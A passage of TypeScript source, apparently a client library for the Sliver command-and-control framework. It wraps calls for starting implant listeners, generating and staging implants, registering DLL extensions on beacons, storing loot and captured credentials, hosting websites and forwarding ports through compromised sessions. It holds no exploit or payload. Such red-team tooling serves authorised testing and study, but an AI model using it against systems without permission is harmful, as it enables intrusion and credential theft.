      try {
        return await this.workbenchArtifactRpc.registerExtension({
          Name: name,
          Data: data,
          OS: extension.os,
          Init: init,
          Request: request,
        }, { signal });
      } finally {
        data.fill(0);
      }
    });
  }

  /**
   * Fetch exactly one registration result. Sliver stores the original DLL in
   * beacon task content, so the small task-content channel cannot receive it.
   */
  async fetchNativeExtensionRegistrationTask(
    beaconId: string,
    taskId: string,
    expectedExtensionName: string,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ): Promise<BeaconTask> {
    assertNonEmptyString(beaconId, "Beacon id");
    assertNonEmptyString(taskId, "Task id");
    const name = checkedNativeExtensionName(expectedExtensionName);
    const task = await withTimeoutSignal(timeoutSeconds, (signal) =>
      this.workbenchArtifactRpc.getBeaconTaskContent({ ID: taskId }, { signal }),
    );
    try {
      if (task.ID !== taskId || task.BeaconID !== beaconId || task.Description !== "RegisterExtensionReq") {
        throw new Error("Native extension registration task identity mismatch");
      }
      if (task.Request.length > NATIVE_EXTENSION_MAX_BYTES + NATIVE_EXTENSION_TASK_MAX_OVERHEAD_BYTES ||
        task.Response.length > NATIVE_EXTENSION_REGISTRATION_RESPONSE_MAX_BYTES) {
        throw new Error("Native extension registration task exceeds its byte limit");
      }
      let registeredName: string;
      try {
        registeredName = RegisterExtensionReq.decode(Envelope.decode(task.Request).Data).Name;
      } catch {
        throw new Error("Native extension registration task request is invalid");
      }
      if (registeredName !== name) {
        throw new Error("Native extension registration name mismatch");
      }
      return task;
    } catch (error) {
      task.Request.fill(0);
      task.Response.fill(0);
      throw error;
    }
  }

  cancelBeaconTask(taskId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<BeaconTask> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.artifactRpc.cancelBeaconTask({ ID: taskId }, { signal }),
    );
  }

  getJobs(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Jobs> {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.getJobs(this.empty, { signal }));
  }

  killJob(jobId: number, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.killJob({ ID: jobId }, { signal }));
  }

  restartJobs(jobIds: number[], timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      await this.rpc.restartJobs({ JobIDs: jobIds }, { signal });
    });
  }

  startMTLSListener(host: string, port: number, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.startMTLSListener({ Host: host, Port: port }, { signal }));
  }

  startWGListener(
    host: string,
    port: number,
    tunIP: string,
    nPort: number,
    keyPort: number,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.startWGListener({ Host: host, Port: port, TunIP: tunIP, NPort: nPort, KeyPort: keyPort }, { signal }),
    );
  }

  startDNSListener(
    domains: string[],
    canaries: boolean,
    host: string,
    port: number,
    enforceOTP = false,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.startDNSListener(
        { Domains: domains, Canaries: canaries, Host: host, Port: port, EnforceOTP: enforceOTP },
        { signal },
      ),
    );
  }

  startHTTPListener(
    domain: string,
    host: string,
    port: number,
    website = "",
    enforceOTP = true,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return this.startHTTPListenerWithOptions({ domain, host, port, website, enforceOTP }, timeoutSeconds);
  }

  startHTTPListenerWithOptions(options: HTTPListenerOptions, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const request: HTTPListenerReq = {
      Domain: options.domain ?? "",
      Host: options.host,
      Port: options.port,
      Secure: false,
      Website: options.website ?? "",
      Cert: Buffer.alloc(0),
      Key: Buffer.alloc(0),
      ACME: false,
      EnforceOTP: options.enforceOTP ?? true,
      LongPollTimeout: options.longPollTimeoutNanoseconds ?? "1000000000",
      LongPollJitter: options.longPollJitterNanoseconds ?? "2000000000",
      RandomizeJARM: false,
    };

    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.startHTTPListener(request, { signal }));
  }

  startHTTPSListener(
    domain: string,
    host: string,
    port: number,
    website = "",
    acme = false,
    cert?: Buffer,
    key?: Buffer,
    enforceOTP = true,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return this.startHTTPSListenerWithOptions(
      { domain, host, port, website, acme, cert, key, enforceOTP },
      timeoutSeconds,
    );
  }

  startHTTPSListenerWithOptions(options: HTTPSListenerOptions, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const request: HTTPListenerReq = {
      Domain: options.domain ?? "",
      Host: options.host,
      Port: options.port,
      Secure: true,
      Website: options.website ?? "",
      ACME: options.acme ?? false,
      Cert: options.cert ?? Buffer.alloc(0),
      Key: options.key ?? Buffer.alloc(0),
      EnforceOTP: options.enforceOTP ?? true,
      LongPollTimeout: options.longPollTimeoutNanoseconds ?? "1000000000",
      LongPollJitter: options.longPollJitterNanoseconds ?? "2000000000",
      RandomizeJARM: options.randomizeJARM ?? true,
    };

    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.startHTTPSListener(request, { signal }));
  }

  startTCPStagerListener(host: string, port: number, data: Buffer, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return this.startTCPStagerListenerWithOptions({ Protocol: 0, Host: host, Port: port, Data: data, ProfileName: "" }, timeoutSeconds);
  }

  startTCPStagerListenerWithOptions(request: StagerListenerReq, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.artifactRpc.startTCPStagerListener(request, { signal }));
  }

  getCompiler(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Compiler> {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.inventoryRpc.getCompiler(this.empty, { signal }));
  }

  generateUniqueIP(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<UniqueWGIP> {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.generateUniqueIP(this.empty, { signal }));
  }

  /** Generate with the complete upstream request; returns bytes, identity, and workspace metadata. */
  generate(request: DeepPartial<GenerateReq>, timeoutSeconds: OperationTimeout = 0): Promise<Generate> {
    return withTimeoutSignal(operationOptions(timeoutSeconds, 0), (signal) =>
      this.buildArtifactRpc.generate(GenerateReq.create(request), { signal }),
    );
  }

  generateSpoofMetadata(req: GenerateSpoofMetadataReq, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      await this.artifactRpc.generateSpoofMetadata(req, { signal });
    });
  }

  regenerate(implantName: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Generate> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.buildArtifactRpc.regenerate({ ImplantName: implantName }, { signal }),
    );
  }

  generateStage(request: DeepPartial<GenerateStageReq>, timeoutSeconds: OperationTimeout = 0): Promise<Generate> {
    return withTimeoutSignal(operationOptions(timeoutSeconds, 0), (signal) =>
      this.buildArtifactRpc.generateStage(GenerateStageReq.create(request), { signal }),
    );
  }

  stageImplantBuild(buildNames: string[], timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      await this.rpc.stageImplantBuild({ Build: buildNames }, { signal });
    });
  }

  implantBuilds(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.inventoryRpc.implantBuilds(this.empty, { signal }));
  }

  deleteImplantBuild(name: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      await this.rpc.deleteImplantBuild({ Name: name }, { signal });
    });
  }

  canaries(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.canaries(this.empty, { signal }));
  }

  /** Catalog filters apply to both cores and transforms; availability is live server state. */
  listBuildSpecs(query: DeepPartial<BuildSpecQuery> = {}, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.inventoryRpc.listBuildSpecs(BuildSpecQuery.create(query), { signal }),
    );
  }

  getBuildSpec(kind: BuildSpecKind, ref: DeepPartial<BuildSpecRef>, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.inventoryRpc.getBuildSpec(BuildSpecRequest.create({ Kind: kind, Ref: ref }), { signal }),
    );
  }

  /** Resolve a pipeline without running it. The server omits per-build Inputs from the plan. */
  planBuild(request: DeepPartial<BuildRequest>, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.buildArtifactRpc.planBuild(BuildRequest.create(request), { signal }),
    );
  }

  /** Wait for execution and return its full record, including FAILED records. No deadline by default. */
  executeBuild(request: DeepPartial<BuildRequest>, timeoutSeconds: OperationTimeout = 0) {
    return withTimeoutSignal(operationOptions(timeoutSeconds, 0), (signal) =>
      this.buildArtifactRpc.executeBuild(BuildRequest.create(request), { signal }),
    );
  }

  getBuildRecord(id: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    assertNonEmptyString(id, "Build record id");
    return withTimeoutSignal(timeoutSeconds, (signal) => this.inventoryRpc.getBuildRecord({ ID: id }, { signal }));
  }

  /** Retrieve the current artifact revision together with its observed metadata. */
  getBuildArtifact(id: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    assertNonEmptyString(id, "Build record id");
    return withTimeoutSignal(timeoutSeconds, (signal) => this.buildArtifactRpc.getBuildArtifact({ ID: id }, { signal }));
  }

  /** Includes migration failures; inspect each document's MigrationError before using it. */
  listBuildProfiles(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.inventoryRpc.listBuildProfiles(this.empty, { signal }));
  }

  getBuildProfile(name: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    assertNonEmptyString(name, "Build profile name");
    return withTimeoutSignal(timeoutSeconds, (signal) => this.inventoryRpc.getBuildProfile({ Name: name }, { signal }));
  }

  /** Validate and canonicalize YAML without storing a profile. */
  validateBuildProfile(yaml: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    assertBuildProfileYAML(yaml);
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.validateBuildProfile({ YAML: yaml }, { signal }));
  }

  /** Import a YAML profile; the server enforces increasing profile revisions. */
  importBuildProfile(yaml: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    assertBuildProfileYAML(yaml);
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.importBuildProfile({ YAML: yaml }, { signal }));
  }

  deleteBuildProfile(name: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    assertNonEmptyString(name, "Build profile name");
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      await this.rpc.deleteBuildProfile({ Name: name }, { signal });
    });
  }

  /** Execute a frozen profile with the server-supported per-build overrides. */
  executeProfileBuild(request: DeepPartial<BuildProfileExecuteRequest>, timeoutSeconds: OperationTimeout = 0) {
    return withTimeoutSignal(operationOptions(timeoutSeconds, 0), (signal) =>
      this.buildArtifactRpc.executeProfileBuild(BuildProfileExecuteRequest.create(request), { signal }),
    );
  }

  /** Worker inventory includes capabilities and scheduling status, never session tokens. */
  builders(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.inventoryRpc.builders(this.empty, { signal }));
  }

  /**
   * Keep this single-use stream open while serving assignments. The caller supplies a fresh
   * 32-byte SessionToken for each registration. Breaking iteration or disconnecting unregisters it.
   */
  registerBuilder(registration: DeepPartial<Builder>, operation: BuilderRegistrationOptions = {}): AsyncIterable<Event> {
    validateTimeoutSeconds(operation.timeoutSeconds ?? 0);
    const request = Builder.create(registration);
    if (request.SessionToken.length !== 32) throw new Error("Builder session token must contain exactly 32 bytes");
    const client = this;
    let started = false;
    return {
      [Symbol.asyncIterator]() {
        if (started) throw new Error("Builder registration can only be consumed once");
        started = true;
        const rpc = client.rpc;
        const owned = Builder.create(request);
        owned.SessionToken = Buffer.from(request.SessionToken);
        const scope = new RpcStreamOperation(operation, (completed) => {
          owned.SessionToken.fill(0);
          client.builderOperations.delete(completed);
        });
        if (!scope.signal.aborted) client.builderOperations.add(scope);
        try {
          scope.signal.throwIfAborted();
          const metrics = operation.hostMetrics || operation.onHostMetricsRegistration !== undefined;
          return rpcStreamIterator(rpc.builderRegister(owned, {
            signal: scope.signal,
            ...(metrics ? { metadata: Metadata({ [HOST_METRICS_CAPABILITY_HEADER]: "v1" }) } : {}),
            onHeader: (metadata) => {
              const id = metadata.get(HOST_METRICS_REGISTRATION_HEADER);
              if (typeof id !== "string" || !id) return;
              try {
                Promise.resolve(operation.onHostMetricsRegistration?.(id)).catch((error: unknown) => scope.abort(error));
              } catch (error) {
                scope.abort(error);
              }
            },
          }), scope);
        } catch (error) {
          scope.abort();
          throw error;
        }
      },
    };
  }

  updateBuilderStatus(report: DeepPartial<BuilderStatusReport>, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      await this.rpc.builderUpdateStatus(BuilderStatusReport.create(report), { signal });
    });
  }

  getBuilderStep(ref: DeepPartial<BuilderStepRef>, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.buildArtifactRpc.builderGetStep(BuilderStepRef.create(ref), { signal }),
    );
  }

  submitBuilderStep(result: DeepPartial<BuilderStepResult>, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      await this.buildArtifactRpc.builderSubmitStep(BuilderStepResult.create(result), { signal });
    });
  }

  lootAll(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      const res = await this.inventoryRpc.lootAll(this.empty, { signal });
      return res.Loot;
    });
  }

  lootAdd(loot: Loot, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.artifactRpc.lootAdd(loot, { signal }));
  }

  lootUpdate(loot: Loot, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.artifactRpc.lootUpdate(loot, { signal }));
  }

  lootRemove(lootId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      await this.rpc.lootRm({ ID: lootId }, { signal });
    });
  }

  lootContent(lootId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.artifactRpc.lootContent({ ID: lootId }, { signal }));
  }

  credentialsAll(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Credential[]> {
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      const response = await this.inventoryRpc.creds(this.empty, { signal });
      return response.Credentials;
    });
  }

  credentialById(credentialId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Credential> {
    assertBoundedNonEmptyString(credentialId, "Credential id", CREDENTIAL_ID_MAX_CHARACTERS);
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.getCredByID({ ID: credentialId }, { signal }),
    );
  }

  credentialAdd(credential: Credential, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    assertBoundedString(credential.Username, "Credential username", CREDENTIAL_METADATA_MAX_CHARACTERS);
    assertBoundedString(credential.Collection, "Credential collection", CREDENTIAL_METADATA_MAX_CHARACTERS);
    assertCredentialSecret(credential.Plaintext, "Credential plaintext");
    assertCredentialSecret(credential.Hash, "Credential hash");
    if (!credential.Plaintext && !credential.Hash) {
      throw new Error("Credential plaintext or hash must not be empty");
    }
    if (!Number.isSafeInteger(credential.HashType)) {
      throw new Error("Credential hash type must be an integer");
    }
    const request: Credential = {
      ID: "",
      Username: credential.Username,
      Plaintext: credential.Plaintext,
      Hash: credential.Hash,
      HashType: credential.HashType,
      IsCracked: Boolean(credential.Hash && credential.Plaintext),
      OriginHostUUID: "",
      Collection: credential.Collection,
    };
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      await this.rpc.credsAdd({ Credentials: [request] }, { signal });
    });
  }

  credentialRemove(credentialId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    assertBoundedNonEmptyString(credentialId, "Credential id", CREDENTIAL_ID_MAX_CHARACTERS);
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      await this.rpc.credsRm({ Credentials: [{ ID: credentialId }] }, { signal });
    });
  }

  credentialSniffHashType(hash: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Credential["HashType"]> {
    assertCredentialSecret(hash, "Credential hash");
    if (!hash) throw new Error("Credential hash must not be empty");
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      const response = await this.rpc.credsSniffHashType({ Hash: hash }, { signal });
      return response.HashType;
    });
  }

  websites(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      const res = await this.inventoryRpc.websites(this.empty, { signal });
      return res.Websites;
    });
  }

  website(name: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.artifactRpc.website({ Name: name }, { signal }));
  }

  websiteRemove(name: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      await this.rpc.websiteRemove({ Name: name }, { signal });
    });
  }

  websiteAddContent(name: string, contents: Record<string, WebContent>, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.artifactRpc.websiteAddContent({ Name: name, Contents: contents }, { signal }),
    );
  }

  websiteUpdateContent(name: string, contents: Record<string, WebContent>, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.artifactRpc.websiteUpdateContent({ Name: name, Contents: contents }, { signal }),
    );
  }

  websiteRemoveContent(name: string, paths: string[], timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.artifactRpc.websiteRemoveContent({ Name: name, Paths: paths }, { signal }),
    );
  }

  /** Creates a channel owned by the authenticated operator. */
  async chatCreateChannel(name: string, options: ChatChannelOptions = {}, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const request = { Name: chatChannelName(name), ...chatChannelSettings(options) };
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.chatCreateChannel(request, { signal }));
  }

  /** Lists visible channels and retains NextName for exclusive name pagination. */
  async chatListChannels(options: ChatPageOptions = {}, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const request = {
      AfterName: options.afterName === undefined || options.afterName === "" ? "" : chatChannelName(options.afterName, true),
      Limit: chatInteger(options.limit ?? 0, "Chat page limit", 200),
    };
    return withTimeoutSignal(timeoutSeconds, (signal) => this.inventoryRpc.chatListChannels(request, { signal }));
  }

  async chatGetChannel(channelId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const request = { ChannelID: chatChannelId(channelId) };
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.chatGetChannel(request, { signal }));
  }

  /** Omitted settings remain unchanged; empty text, false, and zero are explicit updates. */
  async chatUpdateChannel(channelId: string, changes: ChatChannelOptions, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const request = { ChannelID: chatChannelId(channelId), ...chatChannelSettings(changes) };
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.chatUpdateChannel(request, { signal }));
  }

  async chatJoinChannel(channelId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const request = { ChannelID: chatChannelId(channelId) };
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.chatJoinChannel(request, { signal }));
  }

  async chatPartChannel(channelId: string, reason = "", timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    const request = { ChannelID: chatChannelId(channelId), Reason: chatText(reason, "Chat reason", 512) };
    await withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.chatPartChannel(request, { signal }));
  }

  /** Setting OWNER transfers channel ownership under the server's authorization rules. */
  async chatSetMemberRole(channelId: string, operatorName: string, role: ChatRole, reason = "", timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    const request = {
      ChannelID: chatChannelId(channelId),
      OperatorName: chatOperatorName(operatorName),
      Role: chatInteger(role, "Chat role", ChatRole.CHAT_ROLE_OWNER),
      Reason: chatText(reason, "Chat reason", 512),
    };
    await withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.chatSetMemberRole(request, { signal }));
  }

  async chatInvite(channelId: string, operatorName: string, reason = "", timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    const request = {
      ChannelID: chatChannelId(channelId), OperatorName: chatOperatorName(operatorName),
      Reason: chatText(reason, "Chat reason", 512),
    };
    await withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.chatInvite(request, { signal }));
  }

  async chatKick(channelId: string, operatorName: string, reason = "", timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    const request = {
      ChannelID: chatChannelId(channelId), OperatorName: chatOperatorName(operatorName),
      Reason: chatText(reason, "Chat reason", 512),
    };
    await withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.chatKick(request, { signal }));
  }

  async chatBan(channelId: string, operatorName: string, reason = "", timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    const request = {
      ChannelID: chatChannelId(channelId), OperatorName: chatOperatorName(operatorName),
      Reason: chatText(reason, "Chat reason", 512),
    };
    await withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.chatBan(request, { signal }));
  }

  async chatUnban(channelId: string, operatorName: string, reason = "", timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    const request = {
      ChannelID: chatChannelId(channelId), OperatorName: chatOperatorName(operatorName),
      Reason: chatText(reason, "Chat reason", 512),
    };
    await withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.chatUnban(request, { signal }));
  }

  async chatListBans(channelId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const request = { ChannelID: chatChannelId(channelId) };
    return withTimeoutSignal(timeoutSeconds, (signal) => this.inventoryRpc.chatListBans(request, { signal }));
  }

  /** Sends a channel message or DM; MESSAGE, NOTICE, and ACTION all use this method. */
  async chatSendMessage(
    target: ChatTarget,
    body: string,
    kind: ChatMessageKind = ChatMessageKind.CHAT_MESSAGE_KIND_MESSAGE,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    const request = {
      ...chatTarget(target),
      Body: chatText(body, "Chat message", 4096, true),
      Kind: chatInteger(kind, "Chat message kind", ChatMessageKind.CHAT_MESSAGE_KIND_ACTION),
    };
    if (!body.trim()) throw new Error("Chat message must not be empty");
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.chatSendMessage(request, { signal }));
  }

  /** Returns chronological events and private read state. All cursors remain decimal strings. */
  async chatGetHistory(target: ChatTarget, options: ChatHistoryOptions = {}, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const request = {
      ...chatTarget(target),
      AfterID: chatCursor(options.afterId),
      BeforeID: chatCursor(options.beforeId),
      Limit: chatInteger(options.limit ?? 0, "Chat page limit", 200),
    };
    if (request.AfterID !== "0" && request.BeforeID !== "0") {
      throw new Error("Chat history after and before cursors are mutually exclusive");
    }
    return withTimeoutSignal(timeoutSeconds, (signal) => this.inventoryRpc.chatGetHistory(request, { signal }));
  }

  async chatListDMs(options: ChatPageOptions = {}, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const request = {
      AfterName: chatOperatorName(options.afterName ?? "", true),
      Limit: chatInteger(options.limit ?? 0, "Chat page limit", 200),
    };
    return withTimeoutSignal(timeoutSeconds, (signal) => this.inventoryRpc.chatListDMs(request, { signal }));
  }

  /** Empty text clears the authenticated operator's away status. */
  async chatSetAway(message = "", timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const request = { Message: chatText(message, "Chat away message", 512) };
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.chatSetAway(request, { signal }));
  }

  /** Empty operatorName selects the authenticated caller. */
  async chatGetPresence(operatorName = "", timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const request = { OperatorName: chatOperatorName(operatorName, true) };
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.chatGetPresence(request, { signal }));
  }

  /** Advances only the caller's read cursor. The server validates conversation membership and never rewinds it. */
  async chatMarkRead(target: ChatTarget, throughId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const request = { ...chatTarget(target), ThroughID: chatCursor(throughId) };
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.chatMarkRead(request, { signal }));
  }

  /** Searches literal message text. Retains HasMore and NextBeforeID for backward pagination. */
  async chatSearch(query: string, options: ChatSearchOptions = {}, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const request = {
      ...(options.target === undefined ? { ChannelID: "", OperatorName: "" } : chatTarget(options.target)),
      Query: chatText(query, "Chat search query", 512, true),
      ActorName: chatOperatorName(options.actorName ?? "", true),
      AfterTime: chatSearchTime(options.afterTime),
      BeforeTime: chatSearchTime(options.beforeTime),
      BeforeID: chatCursor(options.beforeId),
      Limit: chatInteger(options.limit ?? 0, "Chat page limit", 200),
    };
    if (request.BeforeTime !== "0" && BigInt(request.AfterTime) >= BigInt(request.BeforeTime)) {
      throw new RangeError("Chat search after time must precede before time");
    }
    return withTimeoutSignal(timeoutSeconds, (signal) => this.inventoryRpc.chatSearch(request, { signal }));
  }

  /** Explicitly opens chat and attempts the server's one-time default-channel enrollment. */
  async chatOpen(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.chatOpen(this.empty, { signal }));
  }

  // --- High-level helpers (ergonomic wrappers) ---

  async operators(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Operator[]> {
    const res = await this.getOperators(timeoutSeconds);
    return res.Operators;
  }

  async sessions(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Session[]> {
    const res = await this.getSessions(timeoutSeconds);
    return res.Sessions;
  }

  async beacons(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Beacon[]> {
    const res = await this.getBeacons(timeoutSeconds);
    return res.Beacons;
  }

  async jobs(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    const res = await this.getJobs(timeoutSeconds);
    return res.Active;
  }

  /** Starts a bounded local TCP listener whose connections traverse the selected session. */
  startPortForward(
    sessionId: string,
    options: PortForwardOptions,
    operation?: ForwardingOperationOptions,
  ): Promise<PortForward> {
    const normalizedSessionId = normalizeForwardingIdentifier(sessionId, "Session id");
    return this.enqueueLifecycle(async () => {
      const tunnels = this.tunnels;
      if (!tunnels) throw new Error("SliverClient is not connected");
      const forward = await createPortForward({
        rpc: this.clientFor("tunnel-stream"),
        tunnels,
        sessionId: normalizedSessionId,
        options,
        operation,
        request: (timeoutSeconds: OperationTimeout) => this.sessionRequest(normalizedSessionId, timeoutSeconds),
        onClosed: (closed) => this.managedPortForwards.delete(closed),
      });
      this.managedPortForwards.add(forward);
      if (forward.state.status === "closed" || forward.state.status === "failed") {
        this.managedPortForwards.delete(forward);
      }
      return forward;
    });
  }

  /** Returns an immutable snapshot of local port-forward handles owned by this client. */
  listPortForwards(): readonly PortForward[] {
